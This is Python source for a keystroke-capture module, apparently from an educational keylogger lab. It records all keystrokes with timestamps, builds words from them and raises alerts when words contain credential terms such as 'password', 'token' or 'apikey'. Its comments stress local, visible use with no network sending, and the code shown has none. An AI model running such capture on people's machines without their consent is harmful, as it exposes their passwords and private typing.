"""
keylogger.py — Core keystroke capture module for Secure Keystroke Lab.
Uses pynput to listen for keyboard events locally.

ETHICAL USE ONLY: This module is designed for cybersecurity education.
It runs entirely locally, with full console visibility.
No network transmission, no stealth, no persistence.
"""

from pynput import keyboard
from datetime import datetime
import threading
import time


# Words that trigger a keyword alert when typed
ALERT_KEYWORDS = [
    "password", "passwd", "secret", "admin", "root",
    "login", "credential", "apikey", "token", "private"
]


class KeystrokeCapture:
    """
    Listens for keyboard events using pynput.
    Fires callbacks for each keystroke and word-completion events.
    """

    def __init__(
        self,
        on_key_callback=None,
        on_word_callback=None,
        on_alert_callback=None,
    ):
        """
        Initialise the keystroke capture engine.

        Args:
            on_key_callback (callable|None): Called with (key_event_dict) per keystroke.
            on_word_callback (callable|None): Called with (word: str) when a word is completed.
            on_alert_callback (callable|None): Called with (keyword: str) on keyword match.
        """
        self.on_key_callback = on_key_callback
        self.on_word_callback = on_word_callback
        self.on_alert_callback = on_alert_callback

        self._listener: keyboard.Listener | None = None
        self._running = False
        self._lock = threading.Lock()

        # Accumulate characters into words
        self._current_word: list[str] = []

        # Session timing
        self._session_start: float | None = None

    # ------------------------------------------------------------------ #
    #  Lifecycle                                                           #
    # ------------------------------------------------------------------ #

    def start(self):
        """
        Start the keyboard listener in a background thread.
        Non-blocking — returns immediately.
        """
        if self._running:
            return
        self._session_start = time.time()
        self._running = True
        self._listener = keyboard.Listener(
            on_press=self._on_press,
            on_release=self._on_release,
            suppress=False,   # Never suppress — visible to user at all times
        )
        self._listener.start()

    def stop(self):
        """
        Stop the keyboard listener gracefully.
        Flushes any partial word accumulator.
        """
        if not self._running:
            return
        self._running = False
        if self._listener:
            self._listener.stop()
            self._listener = None

        # Flush any remaining word fragment
        with self._lock:
            if self._current_word:
                word = "".join(self._current_word)
                self._current_word.clear()
                if self.on_word_callback:
                    self.on_word_callback(word)

    @property
    def is_running(self) -> bool:
        return self._running

    @property
    def session_duration(self) -> float:
        """Return seconds elapsed since capture started."""
        if self._session_start is None:
            return 0.0
        return time.time() - self._session_start

    # ------------------------------------------------------------------ #
    #  Internal event handlers                                            #
    # ------------------------------------------------------------------ #

    def _on_press(self, key):
        """
        Called by pynput on every key press.
        Builds key event dict and dispatches to callback.
        """
        if not self._running:
            return

        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
        key_name, is_special = self._parse_key(key)

        event = {
            "timestamp": timestamp,
            "key": key_name,
            "is_special": is_special,
        }

        # Dispatch to main callback
        if self.on_key_callback:
            self.on_key_callback(event)

        # Word accumulation logic
        with self._lock:
            if not is_special and len(key_name) == 1:
                self._current_word.append(key_name)
            elif key_name in ("space", "enter", "tab"):
                # Word boundary reached
                if self._current_word:
                    word = "".join(self._current_word).lower()
                    self._current_word.clear()
                    self._dispatch_word(word)
            elif key_name == "backspace":
                if self._current_word:
                    self._current_word.pop()

    def _on_release(self, key):
        """
        Called by pynput on key release.
        Unused here but available for future extensions.
        """
        pass

    def _parse_key(self, key) -> tuple[str, bool]:
        """
        Convert a pynput Key object into a human-readable name.

        Returns:
            (key_name: str, is_special: bool)
        """
        try:
            # Regular character key
            return key.char if key.char else "?", False
        except AttributeError:
            # Special key (shift, ctrl, enter, etc.)
            name = str(key).replace("Key.", "").lower()
            return name, True

    def _dispatch_word(self, word: str):
        """
        Fire word and keyword-alert callbacks.
        Must be called while _lock is held by caller (or safe context).
        """
        if self.on_word_callback:
            self.on_word_callback(word)

        # Check against alert keyword list (case-insensitive)
        for kw in ALERT_KEYWORDS:
            if kw in word:
                if self.on_alert_callback:
                    self.on_alert_callback(kw)
                break
